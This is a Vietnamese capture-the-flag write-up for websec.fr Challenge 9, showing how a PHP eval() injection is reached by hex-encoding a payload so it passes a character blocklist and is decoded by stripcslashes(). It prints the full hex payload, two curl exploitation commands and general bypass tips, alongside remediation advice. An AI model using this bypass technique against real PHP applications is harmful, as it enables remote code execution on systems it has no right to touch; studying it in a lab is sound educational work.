# 🔐 websec.fr — Challenge 9 Write-up

> **Chủ đề:** PHP Filter Bypass · `eval()` Code Injection · `stripcslashes` Hex Encoding
> **Nền tảng:** [websec.fr](https://websec.fr/)
> **Tác giả write-up:** Dương Quang Dũng
> **Ngày:** 16/12/2026

---

## 📌 Tóm tắt (TL;DR)

Challenge cho phép **ghi nội dung tuỳ ý vào một file tạm** (`/tmp/<hash>`) rồi **`eval()` lại file đó** qua tham số `cache_file`. Nội dung đầu vào bị một bộ lọc `str_replace` loại bỏ gần hết ký tự đặc biệt (`"`, `'`, `(`, `)`, `$`, `;`…).

**Mấu chốt:** trước khi `eval()`, dữ liệu đi qua `stripcslashes()` — hàm này **giải mã escape kiểu C** (ví dụ `\x65` → `e`). Ký tự `\` **không** nằm trong blocklist, nên ta mã hoá toàn bộ payload PHP thành chuỗi hex `\xNN` để **lọt qua filter**, rồi `stripcslashes()` khôi phục lại thành code thật ngay trước khi thực thi.

```text
Payload (dạng hex của: echo file_get_contents("flag.txt") ):
\x65\x63\x68\x6f\x20\x66\x69\x6c\x65\x5f\x67\x65\x74\x5f\x63\x6f\x6e\x74\x65\x6e\x74\x73\x28\x22\x66\x6c\x61\x67\x2e\x74\x78\x74\x22\x29
```

---

## 🗺️ Mục lục

1. [Phân tích source code](#1--phân-tích-source-code)
2. [Bộ lọc đầu vào](#2--bộ-lọc-đầu-vào)
3. [Xác định sink & Ý tưởng](#3--xác-định-sink--ý-tưởng)
4. [Bypass filter bằng stripcslashes + Hex](#4--bypass-filter-bằng-stripcslashes--hex)
5. [Khai thác](#5--khai-thác)
6. [Lấy Flag](#6--lấy-flag)
7. [Bài học & Cách phòng chống](#7--bài-học--cách-phòng-chống)

---

## 1. 🧩 Phân tích source code

Luồng xử lý chính của server:

- Khi request **GET** có đủ 2 tham số `?c=...&submit=...`, backend tính `sha1(time())` và lưu vào **session**, với thời hạn hiệu lực chỉ **2 giây**.
- Backend tạo một file tại **`/tmp/<hash>`** (hash chính là giá trị `sha1` nói trên).
- **Nội dung file = giá trị `c`** của ta (sau khi qua bộ lọc).

> 💡 Vì nội dung đã được **ghi ra file trên đĩa**, giới hạn "2 giây" của session **không còn quan trọng** — file `/tmp/<hash>` vẫn tồn tại để ta gọi lại sau.

---

## 2. 🚧 Bộ lọc đầu vào

Giá trị `c` bị `str_replace` thay thế các ký tự sau thành **khoảng trắng**:

```php
str_replace(
  ['<?', '?>', '"', "'", '$', '&', '|', '{', '}', ';', '#', ':', '#', ']', '[', ',', '%', '(', ')'],
  ' ',
  $c
);
```

Blocklist "nuốt" gần hết thứ cần để viết PHP: dấu nháy `"'`, ngoặc `()`, `$`, `;`, `{}`… Viết code PHP trực tiếp gần như bất khả thi.

> 🔎 Nhưng để ý: ký tự **`\` (backslash) KHÔNG nằm trong blocklist.** Đây là kẽ hở.

---

## 3. 🎯 Xác định sink & Ý tưởng

Điểm thực thi (sink) nằm ở tham số `cache_file`:

```php
eval( stripcslashes( file_get_contents($_GET['cache_file']) ) );
```

Nghĩa là: server đọc nội dung file do ta chỉ định qua `cache_file`, cho qua `stripcslashes()`, rồi **`eval()`** → thực thi như code PHP.

**Ý tưởng:**
1. Dùng `?c=<payload>&submit=...` để **ghi payload vào `/tmp/<hash>`**.
2. Gọi `?cache_file=/tmp/<hash>` để **`eval()`** payload đó → đọc `flag.txt`.

Vấn đề còn lại: payload bị filter ở bước (1). Cần cách viết code mà không dùng ký tự bị cấm.

---

## 4. 🔁 Bypass filter bằng stripcslashes + Hex

Tìm hiểu `stripcslashes()`: hàm này **bỏ dấu `\`** và **chuyển escape sequence kiểu C thành ký tự** — bao gồm **hex `\xNN`** (và octal, `\n`, `\t`…).

Kết hợp 2 điều:
- Filter **không chặn** `\`, `x`, và các chữ số/hex.
- `stripcslashes()` chạy **ngay trước `eval()`**, biến `\x22` → `"`, `\x28` → `(`, v.v.

→ Chỉ cần mã hoá toàn bộ payload PHP thành chuỗi `\xNN`. Khi ghi vào file, nó chỉ chứa `\`, `x`, hex (đều hợp lệ, qua filter an toàn). Khi `eval()`, `stripcslashes()` khôi phục lại code gốc.

Payload mong muốn:

```php
echo file_get_contents("flag.txt")
```

Mã hoá sang hex (`\xNN`):

```text
\x65\x63\x68\x6f\x20\x66\x69\x6c\x65\x5f\x67\x65\x74\x5f\x63\x6f\x6e\x74\x65\x6e\x74\x73\x28\x22\x66\x6c\x61\x67\x2e\x74\x78\x74\x22\x29
```

---

## 5. 💥 Khai thác

### Bước 1 — Ghi payload vào `/tmp/<hash>`

Gửi payload qua `c`, kèm `submit` để backend tạo file; lưu cookie session lại:

```bash
curl -v -c cookie.txt \
  "http://<SERVER_IP>/?c=\x65\x63\x68\x6f\x20\x66\x69\x6c\x65\x5f\x67\x65\x74\x5f\x63\x6f\x6e\x74\x65\x6e\x74\x73\x28\x22\x66\x6c\x61\x67\x2e\x74\x78\x74\x22\x29&submit=Submit"
```

Mở `cookie.txt` để lấy **giá trị hash** (tên file `/tmp/<hash>` tương ứng session vừa tạo).

### Bước 2 — Trigger `eval()` qua `cache_file`

Trỏ `cache_file` tới file tạm vừa ghi:

```bash
curl -v "http://<SERVER_IP>/?cache_file=/tmp/<hash>"
```

Server chạy `eval(stripcslashes(file_get_contents("/tmp/<hash>")))` → `stripcslashes` biến chuỗi hex thành `echo file_get_contents("flag.txt")` → thực thi.

---

## 6. 🚩 Lấy Flag

Flag xuất hiện trong **response** của request ở Bước 2:

```text
Flag: ****************
```

> 🎉 Hoàn thành: ghi payload hex vượt filter → `stripcslashes` giải mã → `eval()` thực thi → đọc `flag.txt`.

---

## 7. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- Khi blocklist chặn ký tự, hãy tìm **hàm giải mã/biến đổi chạy sau filter** (`stripcslashes`, `stripslashes`, `html_entity_decode`, `urldecode`, `base64_decode`…). Nếu ký tự "cầu nối" (ở đây là `\`) không bị chặn, filter coi như vô dụng.
- `stripcslashes()` hỗ trợ `\xNN`, `\NNN` (octal) → kênh mã hoá tiện để nhét ký tự bị cấm.
- Ghi payload ra file trên đĩa (`/tmp`) giúp **vượt qua giới hạn thời gian** của session/token.

### Về phía phòng thủ (Remediation)
- **Không bao giờ dùng `eval()`** trên dữ liệu bắt nguồn từ người dùng — đây là lỗi gốc rễ. Thay bằng logic tường minh.
- **Blocklist là chống chỉ định**; nếu buộc phải lọc, dùng **allowlist** nghiêm ngặt và **không giải mã lại** dữ liệu sau khi đã kiểm duyệt.
- Không `include`/`file_get_contents` theo đường dẫn do người dùng kiểm soát (`cache_file`); cố định danh sách file hợp lệ.
- Chạy ứng dụng với quyền tối thiểu; không đặt `flag.txt` ở nơi tiến trình web đọc được nếu không cần.

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by Dương Quang Dũng*

</div>
